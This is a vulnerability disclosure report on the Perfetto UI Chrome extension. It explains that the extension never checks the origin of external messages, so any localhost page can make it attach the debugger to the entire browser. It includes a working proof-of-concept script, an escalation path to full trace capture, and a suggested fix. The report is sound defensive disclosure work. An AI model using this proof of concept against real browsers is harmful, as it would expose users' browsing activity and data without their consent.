# Bug Report: Perfetto UI Extension — Unauthorized chrome.debugger Access from Any localhost Page

## Program
Chrome Extensions Vulnerability Reward Program

## Target
**Extension:** Perfetto UI
**Extension ID:** `lfmkphfpdbjijhpomgecfikhfohaoine`
**Chrome Web Store:** https://chromewebstore.google.com/detail/perfetto-ui/lfmkphfpdbjijhpomgecfikhfohaoine
**Version:** 0.0.0.20 (Manifest V3)

---

## Summary

The Perfetto UI Chrome extension accepts connections from external pages (`externally_connectable`) but **never validates the sender's origin** in its message handler. Any page served from `http://localhost` (or `https://*.perfetto.dev`) can connect to the extension and issue commands that force `chrome.debugger.attach({ targetId: 'browser' })` — granting CDP-level debugger access to the entire Chrome browser — without any user interaction or consent.

This is a **missing authorization check** (CWE-346): the extension trusts the connection origin solely because it matches `externally_connectable`, but never verifies whether the specific connecting page is actually the trusted Perfetto UI application.

---

## Vulnerability Details

### Root Cause

`onUIMessage` (line 78585 of `chrome_extension_bundle.js`) processes all incoming commands without checking `port.sender.url` or `port.sender.origin`:

```javascript
// Line 78580 — connection accepted from any matching origin, no further check:
chrome.runtime.onConnectExternal.addListener((port) => {
    chromeTraceController = new ChromeTracingController(port);
    port.onMessage.addListener(onUIMessage);
});

// Line 78585 — message handler: port.sender is NEVER inspected:
function onUIMessage(message, port) {
    if (message.method === 'ExtensionVersion') {
        port.postMessage({ version: chrome.runtime.getManifest().version });
        return;
    }
    const requestDataArray = message.requestData
        ? binaryDecode(message.requestData)
        : new Uint8Array();
    chromeTraceController.handleCommand(message.method, requestDataArray); // ← direct exec
}
```

Commands that trigger `chrome.debugger.attach({ targetId: 'browser' })` **without requiring any payload**:
- `GetCategories`
- `GetTrackEventDescriptor`

Both call `devtoolsSocket.attachToBrowser()` (line 78205–78217):

```javascript
attachToBrowser(then) {
    this.attachToTarget({ targetId: 'browser' }, then); // ← entire browser, not a single tab
}
attachToTarget(target, then) {
    chrome.debugger.attach(target, '1.3', () => {
        this.target = target;
        this.openCallback();
        then();
    });
}
```

### Attack Surface

The `externally_connectable` manifest allows:
- `*://localhost/*`
- `*://127.0.0.1/*`
- `https://*.perfetto.dev/*`

Any page served from localhost — including local dev servers, apps with SSRF vulnerabilities, or malicious pages opened by a developer — can exploit this.

---

## Steps to Reproduce

**Prerequisites:**
1. Chrome browser with Perfetto UI extension installed (load unpacked from the Chrome Web Store or install directly)
2. A simple HTTP server on localhost

**Reproduce:**

1. Start an HTTP server serving the PoC file:
   ```bash
   python3 -m http.server 8888
   ```

2. Open the following page in Chrome:
   ```
   http://localhost:8888/poc_perfetto_unauthorized_getcategories.html
   ```

3. Click **"Run Attack: GetCategories (Triggers Debugger Attach)"**

4. Observe the `GetCategoriesResponse` received in the Output section.

**PoC source (`poc_perfetto_unauthorized_getcategories.html`):**
```javascript
const EXTENSION_ID = 'lfmkphfpdbjijhpomgecfikhfohaoine';

const port = chrome.runtime.connect(EXTENSION_ID);

port.onMessage.addListener((msg) => {
    if (msg.type === 'GetCategoriesResponse') {
        console.log('Debugger access confirmed. Categories:', msg.categories);
        // Extension has called chrome.debugger.attach({ targetId: 'browser' })
    }
});

// No requestData needed — triggers chrome.debugger.attach immediately
port.postMessage({ method: 'GetCategories' });
```

---

## Expected Behavior

The extension should validate that the connecting page is specifically `https://ui.perfetto.dev` before processing any commands. Connections from other origins (including `localhost`) should be rejected.

---

## Actual Behavior

The extension processes the `GetCategories` command from `localhost` without any validation and returns the full list of Chrome DevTools Protocol trace categories, confirming that `chrome.debugger.attach({ targetId: 'browser' })` was successfully invoked.

**Screenshot evidence:** `Screenshot 2026-03-25 at 20.06.06.png`

Response received (partial):
```json
[
  "AccountFetcherService",
  "Blob",
  "CacheStorage",
  "CameraStream",
  "Calculators",
  "ContentToJam",
  "FileSystem",
  "GAMEPAD",
  "IndexedDB",
  "Java",
  "PlatformMalloc",
  "BLE",
  "SiteEngagement",
  "accessibility",
  "android_ui_jank",
  ... (247 total categories)
]
```

---

## Impact

An attacker who can get a user to open any page on `localhost` (e.g., via a malicious local dev tool, a localhost service with SSRF, or a crafted link opened in a local server context) can:

1. **Attach Chrome's debugger to the entire browser** via `chrome.debugger.attach({ targetId: 'browser' })` — without the yellow DevTools warning bar appearing (the bar only appears for tab-level debugger attachment)
2. **Confirm whether the user has Perfetto UI installed** via `ExtensionVersion` probe (no permissions needed)
3. **Enumerate all installed trace categories** leaking browser capabilities and installed software signatures
4. **Escalate to full trace capture** by sending `EnableTracing` with a minimal protobuf payload, recording JS call stacks, network requests, navigation URLs, and performance events for the duration of `durationMs`

This is an **authorization flaw** that affects the confidentiality of user data. The `chrome.debugger` API with `targetId: 'browser'` is one of the most powerful APIs available to Chrome extensions and should not be accessible to untrusted origins.

---

## Suggested Fix

Add origin validation in `onUIMessage`:

```javascript
const TRUSTED_ORIGINS = new Set([
    'https://ui.perfetto.dev',
    'https://perfetto.dev',
]);

function onUIMessage(message, port) {
    const senderOrigin = new URL(port.sender.url).origin;
    if (!TRUSTED_ORIGINS.has(senderOrigin)) {
        port.postMessage({ type: 'ErrorResponse', error: 'Unauthorized' });
        return;
    }
    // ... existing logic
}
```

Additionally, restrict `externally_connectable` to the specific trusted origins instead of the wildcard `*.perfetto.dev`.
